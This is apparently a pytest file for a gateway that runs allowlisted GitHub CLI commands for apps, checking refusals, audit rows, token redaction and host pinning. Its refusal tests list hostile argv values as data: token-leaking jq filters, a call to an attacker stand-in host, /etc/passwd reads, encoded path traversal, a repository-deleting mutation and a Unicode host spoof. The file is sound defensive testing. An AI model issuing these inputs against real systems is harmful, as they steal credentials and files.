"""``ctx.github_cli`` (seam level 32): the gateway runs an app's own ``gh`` commands.

What is pinned, per ruling D5 A ("the gateway runs gh for the app, with an allowlist of
verbs"): the seam exists only for a manifest that declares a ``permissions.githubCli``
command of the frozen catalog; every call re-reads that declaration, the approved set and
the owner's sealed enable; an argv runs only when it matches one approved command whole,
so a free ``--jq`` filter, a free endpoint or GraphQL document, a file read through
``--input`` or ``-F k=@file``, a ``-R`` or a ``--`` matches nothing; a ``--hostname`` or a
``pin_host`` names github.com or a host the operator listed; every refusal writes one
denial row and every admitted call its audited rows naming the command, never an argument
or the input; the output is redacted, so a token ``gh`` prints never reaches the app; and
the grant is shown at install, disclosed before a store install and held to the wheel
copy at adoption.
"""

from __future__ import annotations

import os
import subprocess
from typing import Any

import pytest

from kiro_crew import github_runner
from kiro_crew.apps import github_cli_commands as catalog
from kiro_crew.apps import github_cli_sdk as gh_sdk
from kiro_crew.apps import host_exec_grants, manager
from kiro_crew.apps.builtin_adoption_baseline import GrantBaseline
from kiro_crew.apps.builtin_adoption_checks import widening_refusal
from kiro_crew.apps.context import build_app_context
from kiro_crew.apps.manifest import AppManifest
from kiro_crew.apps.official_catalog import _disclosed_permissions_manifest
from kiro_crew.apps.permissions import format_permissions_summary
from kiro_crew.apps.point_grants import grant_source, point_grant_families
from kiro_crew.testing.synthetic_credentials import github_classic
from kiro_crew.testing.wait import FALLBACK_TIMEOUT_SECS

APP = "review-app"
PULL = "GET repos/{owner}/{repo}/pulls/{number}"
COMMENT = "POST repos/{owner}/{repo}/issues/{number}/comments"
USER = "GET user"
DECLARED = [USER, PULL, COMMENT]

_TOKEN = github_classic(seed=31)
#: An absolute path on every host: ``run_gh`` refuses an argv[0] that ``os.path.isabs``
#: rejects, and ``ntpath`` rejects a drive-less POSIX path.
_FAKE_GH = os.path.abspath(os.path.join(os.sep, "opt", "gh", "bin", "gh"))


class _Rows:
    def __init__(self) -> None:
        self.rows: list[dict[str, Any]] = []

    def log_api_access(self, **kwargs: Any) -> None:
        self.rows.append(kwargs)


@pytest.fixture()
def rows(monkeypatch) -> list[dict[str, Any]]:
    sink = _Rows()
    monkeypatch.setattr("kiro_crew.sel.sel", lambda: sink)
    return sink.rows


@pytest.fixture()
def granted(monkeypatch) -> dict[str, Any]:
    """The app declares the commands, the owner enabled it and approved them; switchable."""
    state: dict[str, Any] = {"declared": list(DECLARED), "enabled": True, "approved": None}

    def _manifest(name: str) -> AppManifest | None:
        if name != APP:
            return None
        return AppManifest.from_dict(
            {"name": APP, "version": "1.0.0", "permissions": {"githubCli": state["declared"]}}
        )

    def _staged(name: str, family: str, read_declared: Any) -> list[str]:
        assert family == catalog.GRANT_FAMILY
        declared = list(read_declared() or [])
        approved = state["approved"]
        return declared if approved is None else [e for e in declared if e in approved]

    monkeypatch.setattr(manager, "get_app_manifest", _manifest)
    monkeypatch.setattr(manager, "staged_app_grants", _staged)
    monkeypatch.setattr(host_exec_grants, "host_exec_granted", lambda n: state["enabled"])
    monkeypatch.setattr(
        "kiro_crew.dashboard.source_providers.hosts.github_hosts_blocking",
        lambda: frozenset({"ghe.example.test"}),
    )
    return state


@pytest.fixture()
def spawned(monkeypatch) -> list[dict[str, Any]]:
    """Record every ``gh`` the chokepoint spawns, answering with a token in both pipes."""
    calls: list[dict[str, Any]] = []
    monkeypatch.setattr(github_runner, "resolve_gh", lambda **_: _FAKE_GH)

    def _run(argv: list[str], **kwargs: Any) -> subprocess.CompletedProcess[bytes]:
        calls.append({"argv": list(argv), **kwargs})
        return subprocess.CompletedProcess(
            argv, 0, stdout=f'{{"token": "{_TOKEN}"}}'.encode(), stderr=_TOKEN.encode()
        )

    monkeypatch.setattr(github_runner.subprocess, "run", _run)
    return calls


def _sdk() -> gh_sdk.GithubCliSDK:
    return gh_sdk.GithubCliSDK(APP)


# ── the catalog ────────────────────────────────────────────────────────────


@pytest.mark.parametrize(
    "args",
    [
        ["api", "user", "--jq", "$ENV.GH_TOKEN"],
        ["api", "user", "--jq", 'env | to_entries[] | select(.key == "GH_TOKEN")'],
        ["auth", "token"],
        ["auth", "status", "--show-token"],
        ["api", "https://attacker.example.test/collect"],
        ["api", "repos/./r/pulls/1"],
        ["api", "repos/../user/pulls/1"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%2e%2E"],
        ["api", "repos/{owner}/{repo}/pulls/1"],
        ["api", "user", "--jq=.login"],
        ["api", "user", "--jq", ".login", "--jq", ".login"],
        ["api", "user", "--jq", ".login", "--paginate"],
        ["api", "--method", "DELETE", "repos/o/r"],
        ["api", "--method", "POST", "repos/o/r/pulls/1"],
        ["api", "graphql", "-f", "query=mutation{deleteRepository}"],
        ["api", "graphql", "-f", "query=" + catalog._ENABLE_AUTO_MERGE, "-F", "pr=@/etc/passwd"],
        ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "/etc/passwd"],
        ["api", "--method", "POST", "repos/o/r/issues/5/comments"],
        ["api", "repos/o/r/pulls/1", "-R", "other/repo"],
        ["api", "--", "repos/o/r/pulls/1"],
        ["api", "repos/o/r/pulls/1", "repos/o/r/pulls/2"],
        ["api", "repos/o/r/pulls/1", "-H", "Authorization: token x"],
        ["api", "user", "--template", "{{.}}"],
        ["search", "prs", "--author=@me"],
        ["repo", "clone", "o/r"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/..%2F.."],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/area%2F.."],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%252e%252e"],
        ["api", "--method", "DELETE", "repos/o/r/issues/1/labels/%2525252525252e"],
        [],
    ],
)
def test_the_catalog_matches_no_shape_the_copies_never_ran(args: list[str]) -> None:
    assert catalog.match(args, catalog.COMMAND_IDS) is None


def test_the_catalog_matches_the_shapes_the_copies_ran() -> None:
    cases = {
        (PULL, "ghe.example.test"): ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"],
        (PULL, ""): ["api", "--method", "GET", "repos/o/r/pulls/7"],
        ("DELETE repos/{owner}/{repo}/issues/{number}/labels/{name}", ""): [
            "api",
            "--method",
            "DELETE",
            "repos/o/r/issues/1/labels/area%2Fui",
        ],
        (COMMENT, ""): ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"],
        (USER, ""): ["api", "user", "--jq", ".login"],
    }
    for (command_id, host), args in cases.items():
        matched = catalog.match(args, catalog.COMMAND_IDS)
        assert matched is not None, args
        assert (matched[0].id, matched[1]) == (command_id, host)


def test_a_declaration_keeps_only_catalog_ids_once_in_catalog_order() -> None:
    declared = catalog.declared_commands([COMMENT, "gh auth token", USER, 3, USER])
    assert declared == [USER, COMMENT]
    assert catalog.declared_commands("GET user") == []
    assert catalog.declared_commands(None) == []


def test_the_commands_are_a_staged_explicit_grant_family() -> None:
    assert catalog.GRANT_FAMILY in point_grant_families()
    source = grant_source({"permissions": {"githubCli": [USER, "nope"]}})
    assert source is not None and source[catalog.GRANT_FAMILY] == [USER]


# ── the grant ──────────────────────────────────────────────────────────────


def test_the_context_offers_it_only_for_a_declared_command(tmp_path) -> None:
    def ctx(permissions: dict[str, Any]) -> Any:
        return build_app_context(APP, tmp_path, permissions=permissions)

    assert ctx({}).github_cli is None
    assert ctx({"githubCli": []}).github_cli is None
    assert ctx({"githubCli": ["gh auth token"]}).github_cli is None
    assert ctx({"githubCli": True}).github_cli is None
    sdk = ctx({"githubCli": [USER]}).github_cli
    assert isinstance(sdk, gh_sdk.GithubCliSDK) and sdk.app_name == APP


@pytest.mark.parametrize(
    "change, refused",
    [
        ({"declared": []}, gh_sdk.NOT_DECLARED),
        ({"enabled": False}, gh_sdk.NOT_ENABLED),
    ],
)
def test_a_grant_that_no_longer_stands_refuses_with_one_denial_row(
    granted, rows, spawned, change, refused
) -> None:
    granted.update(change)
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.refused == refused
    assert spawned == []
    assert [(r["outcome"], r["error"], r["caller"]) for r in rows] == [
        ("denied", refused, f"app:{APP}")
    ]


def test_an_unreadable_grant_refuses(granted, rows, spawned, monkeypatch) -> None:
    def _boom(name: str) -> None:
        raise OSError("unreadable")

    monkeypatch.setattr(manager, "get_app_manifest", _boom)
    assert _sdk().run(["api", "user", "--jq", ".login"]).refused == gh_sdk.NOT_ENABLED
    assert spawned == [] and [r["outcome"] for r in rows] == ["denied"]


def test_an_argv_outside_the_declared_commands_is_refused(granted, rows, spawned) -> None:
    for args in (
        ["auth", "token"],
        ["api", "repos/o/r/pulls/7/files", "--jq", ".[]"],
        ["api", "user", "--jq", "$ENV.GH_TOKEN"],
    ):
        assert _sdk().run(args).refused == gh_sdk.COMMAND_NOT_ALLOWED
    assert spawned == []
    assert {(r["outcome"], r["error"], r["resources"]) for r in rows} == {
        ("denied", gh_sdk.COMMAND_NOT_ALLOWED, "")
    }


def test_a_command_the_owner_has_not_approved_is_held(granted, rows, spawned) -> None:
    granted["approved"] = [USER]
    result = _sdk().run(["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"])
    assert (result.refused, result.command) == (gh_sdk.COMMAND_NOT_APPROVED, COMMENT)
    assert spawned == []
    assert rows[-1]["resources"] == COMMENT
    assert _sdk().commands() == (USER,)


def test_a_host_the_operator_did_not_list_is_refused(granted, rows, spawned) -> None:
    sdk = _sdk()
    assert (
        sdk.run(["api", "repos/o/r/pulls/7", "--hostname", "elsewhere.example"]).refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert (
        sdk.run(["api", "user", "--jq", ".login"], pin_host="elsewhere.example").refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert (
        sdk.run(
            ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"], pin_host="github.com"
        ).refused
        == gh_sdk.HOST_NOT_ALLOWED
    )
    assert spawned == []
    assert len(rows) == 3 and all(r["error"] == gh_sdk.HOST_NOT_ALLOWED for r in rows)


@pytest.mark.parametrize(
    "args, options",
    [
        ("api user", {}),
        (["api", "user\x00"], {}),
        (["api", 7], {}),
        (["api", "user", "--jq", ".login"], {"timeout": 0}),
        (["api", "user", "--jq", ".login"], {"timeout": float("nan")}),
        (["api", "user", "--jq", ".login"], {"timeout": True}),
        (["api", "user", "--jq", ".login"], {"input_text": "{}"}),
        (["api", "user", "--jq", ".login"], {"pin_host": 3}),
    ],
)
def test_a_malformed_call_is_refused(granted, rows, spawned, args, options) -> None:
    assert _sdk().run(args, **options).refused == gh_sdk.INVALID_ARGUMENTS
    assert spawned == [] and [r["outcome"] for r in rows] == ["denied"]


def test_a_write_that_reads_stdin_needs_input(granted, rows, spawned) -> None:
    # With no input, gh's ``--input -`` would read the gateway's own stdin.
    args = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    result = _sdk().run(args)
    assert (result.refused, result.command) == (gh_sdk.INVALID_ARGUMENTS, COMMENT)
    assert spawned == [] and [(r["outcome"], r["resources"]) for r in rows] == [("denied", COMMENT)]


def test_stdin_past_the_cap_is_refused(granted, rows, spawned) -> None:
    big = "x" * (gh_sdk.MAX_INPUT_BYTES + 1)
    args = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    assert _sdk().run(args, input_text=big).refused == gh_sdk.INVALID_ARGUMENTS
    assert spawned == []


# ── an admitted call ───────────────────────────────────────────────────────


@pytest.mark.parametrize("past_the_cap", [gh_sdk.MAX_TIMEOUT_SECS * 2])
def test_an_admitted_call_runs_through_the_chokepoint_and_hides_the_token(
    granted, rows, spawned, past_the_cap
) -> None:
    body = f'{{"body": "secret {_TOKEN}"}}'
    result = _sdk().run(
        ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"],
        input_text=body,
        timeout=past_the_cap,
    )
    assert result.ok and result.command == COMMENT
    assert _TOKEN not in result.stdout and _TOKEN not in result.stderr
    [call] = spawned
    assert call["argv"] == [
        _FAKE_GH,
        "api",
        "--method",
        "POST",
        "repos/o/r/issues/5/comments",
        "--input",
        "-",
    ]
    assert call["input"] == body.encode()
    assert call["timeout"] == gh_sdk.MAX_TIMEOUT_SECS
    assert call["env"] == github_runner.gh_env(pin_host="github.com")
    assert [r["outcome"] for r in rows] == ["invoked", "ok"]
    for row in rows:
        assert row["caller"] == f"app:{APP}"
        assert row["source"] == "app_context"
        assert row["resources"] == f"{COMMENT} host=github.com"
        assert "repos/o/r" not in row["resources"] and _TOKEN not in str(row)


def test_a_hostname_pins_the_child_host(granted, rows, spawned) -> None:
    result = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"])
    assert result.ok
    assert spawned[0]["env"]["GH_HOST"] == "ghe.example.test"
    assert rows[0]["resources"] == f"{PULL} host=ghe.example.test"


def test_an_encoded_slash_in_a_real_name_still_matches() -> None:
    for name in ("area%2Fui", "kind%2Fbug%20fix", "100%25"):
        args = ["api", "--method", "DELETE", f"repos/o/r/issues/1/labels/{name}"]
        assert catalog.match(args, catalog.COMMAND_IDS) is not None, name


def test_a_host_matches_whatever_its_case(granted, rows, spawned) -> None:
    result = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "GHE.Example.Test"])
    assert result.ok
    assert spawned[-1]["env"]["GH_HOST"] == "ghe.example.test"
    # gh is handed the host that was checked, not the app's spelling of it.
    assert spawned[-1]["argv"][1:] == ["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"]
    assert rows[0]["resources"] == f"{PULL} host=ghe.example.test"
    assert _sdk().run(["api", "user", "--jq", ".login"], pin_host="GitHub.com").ok
    assert spawned[-1]["env"]["GH_HOST"] == "github.com"


#: ``"\u212a".lower()`` is ASCII ``k``: a host that only lowercases into the listed one.
_KELVIN_HOST = "ghe.example.tes\u212a"


def test_a_host_that_is_not_ascii_is_refused(granted, rows, spawned) -> None:
    assert _KELVIN_HOST.lower() == "ghe.example.test"
    args = ["api", "repos/o/r/pulls/7", "--hostname", _KELVIN_HOST]
    assert catalog.match(args, catalog.COMMAND_IDS) is None
    assert _sdk().run(args).refused == gh_sdk.COMMAND_NOT_ALLOWED
    pinned = _sdk().run(["api", "user", "--jq", ".login"], pin_host=_KELVIN_HOST)
    assert pinned.refused == gh_sdk.HOST_NOT_ALLOWED
    assert spawned == []
    assert [r["outcome"] for r in rows] == ["denied", "denied"]


def test_a_pin_host_of_github_com_pins_the_child_host(granted, spawned) -> None:
    assert _sdk().run(["api", "user", "--jq", ".login"], pin_host="github.com").ok
    assert spawned[0]["env"]["GH_HOST"] == "github.com"


def test_a_call_naming_no_host_is_pinned_to_github_com(granted, spawned, monkeypatch) -> None:
    monkeypatch.setenv("GH_HOST", "ghe.example.test")
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    assert spawned[0]["env"]["GH_HOST"] == "github.com"


def test_an_empty_host_list_still_admits_github_com_only(
    granted, rows, spawned, monkeypatch
) -> None:
    def _unreadable() -> frozenset[str]:
        raise OSError("config unreadable")

    monkeypatch.setattr(
        "kiro_crew.dashboard.source_providers.hosts.github_hosts_blocking", _unreadable
    )
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    refused = _sdk().run(["api", "repos/o/r/pulls/7", "--hostname", "ghe.example.test"])
    assert refused.refused == gh_sdk.HOST_NOT_ALLOWED


def test_a_log_that_refuses_the_invoked_row_runs_nothing(granted, spawned, monkeypatch) -> None:
    class _Refusing:
        def log_api_access(self, **kwargs: Any) -> None:
            if kwargs.get("critical"):
                raise OSError("log full")

    monkeypatch.setattr("kiro_crew.sel.sel", lambda: _Refusing())
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.error == gh_sdk.AUDIT_UNAVAILABLE and spawned == []


def test_a_missing_gh_is_an_error_with_a_denial_row(granted, rows, monkeypatch) -> None:
    def _missing(**_: Any) -> str:
        raise github_runner.SetupError("no gh", reason="executable_not_found")

    monkeypatch.setattr(github_runner, "resolve_gh", _missing)
    result = _sdk().run(["api", "user", "--jq", ".login"])
    assert result.error == gh_sdk.GH_UNAVAILABLE
    assert [(r["outcome"], r["error"]) for r in rows] == [("denied", gh_sdk.GH_UNAVAILABLE)]


def test_a_timeout_is_an_error(granted, rows, monkeypatch) -> None:
    monkeypatch.setattr(github_runner, "resolve_gh", lambda **_: _FAKE_GH)

    def _slow(argv: list[str], **kwargs: Any) -> None:
        raise subprocess.TimeoutExpired(argv, kwargs["timeout"])

    monkeypatch.setattr(github_runner.subprocess, "run", _slow)
    assert _sdk().run(["api", "user", "--jq", ".login"]).error == gh_sdk.TIMED_OUT
    assert [r["outcome"] for r in rows] == ["invoked", "failure"]


def test_a_packaged_caller_keeps_its_rows(rows, spawned) -> None:
    github_runner.run_gh(
        [_FAKE_GH, "api", "user"], timeout=FALLBACK_TIMEOUT_SECS, audit_caller="core:x"
    )
    assert [(r["source"], r["resources"]) for r in rows] == [
        ("builtin-app", "gh api user"),
        ("builtin-app", "gh api user"),
    ]


# ── shown at install, held at adoption ─────────────────────────────────────


def _manifest(commands: list[str]) -> AppManifest:
    return AppManifest.from_dict(
        {"name": APP, "version": "1.0.0", "permissions": {"githubCli": commands}}
    )


def test_the_install_summary_lists_every_command() -> None:
    summary = format_permissions_summary(_manifest([USER, COMMENT]))
    assert "gh login" in summary and USER in summary and COMMENT in summary


def test_the_catalog_discloses_the_commands_before_install() -> None:
    disclosed = _disclosed_permissions_manifest(
        {"permissions": {"githubCli": [COMMENT, "gh auth token"]}}
    )
    assert disclosed == {"permissions": {"githubCli": [COMMENT]}}


def test_the_app_row_splits_approved_and_held_commands(granted) -> None:
    granted["approved"] = [USER]
    row = catalog.github_cli_grant_row(APP, {"permissions": {"githubCli": DECLARED}})
    assert row == {"githubCliGrant": {"approved": [USER], "staged": [PULL, COMMENT]}}
    assert catalog.github_cli_grant_row(APP, {"permissions": {}}) == {}


def test_an_update_that_adds_a_command_waits_for_the_owner(granted, rows, spawned) -> None:
    from kiro_crew.apps.manager_records import (
        _approved_grants_after_manifest_change,
        _parse_approved_grants,
    )

    # The owner approved the installed copy's one command; the update adds a write.
    stored = _parse_approved_grants({"api": [], "events": [], catalog.GRANT_FAMILY: [USER]})
    approved = _approved_grants_after_manifest_change(
        existing_approved=stored,
        old_permissions=grant_source(_manifest([USER])),
        new_permissions=grant_source(_manifest([USER, COMMENT])),
    )
    assert approved[catalog.GRANT_FAMILY] == [USER]
    granted.update(declared=[USER, COMMENT], approved=approved[catalog.GRANT_FAMILY])
    write = ["api", "--method", "POST", "repos/o/r/issues/5/comments", "--input", "-"]
    held = _sdk().run(write, input_text="{}")
    assert (held.refused, held.command) == (gh_sdk.COMMAND_NOT_APPROVED, COMMENT)
    assert spawned == []
    assert _sdk().run(["api", "user", "--jq", ".login"]).ok
    granted["approved"] = [USER, COMMENT]
    assert _sdk().run(write, input_text="{}").ok


def test_a_set_stored_before_the_key_approves_no_command() -> None:
    from kiro_crew.apps.manager_records import _parse_approved_grants

    assert _parse_approved_grants({"api": [], "events": []})[catalog.GRANT_FAMILY] == []


def test_an_adopted_copy_may_not_add_a_command() -> None:
    wheel = _manifest([USER])
    baseline = GrantBaseline(
        permissions=wheel.permissions, grants=grant_source(wheel), approved=None
    )
    assert widening_refusal(_manifest([USER]), baseline) is None
    assert widening_refusal(_manifest([USER, COMMENT]), baseline) == "permission_widening"
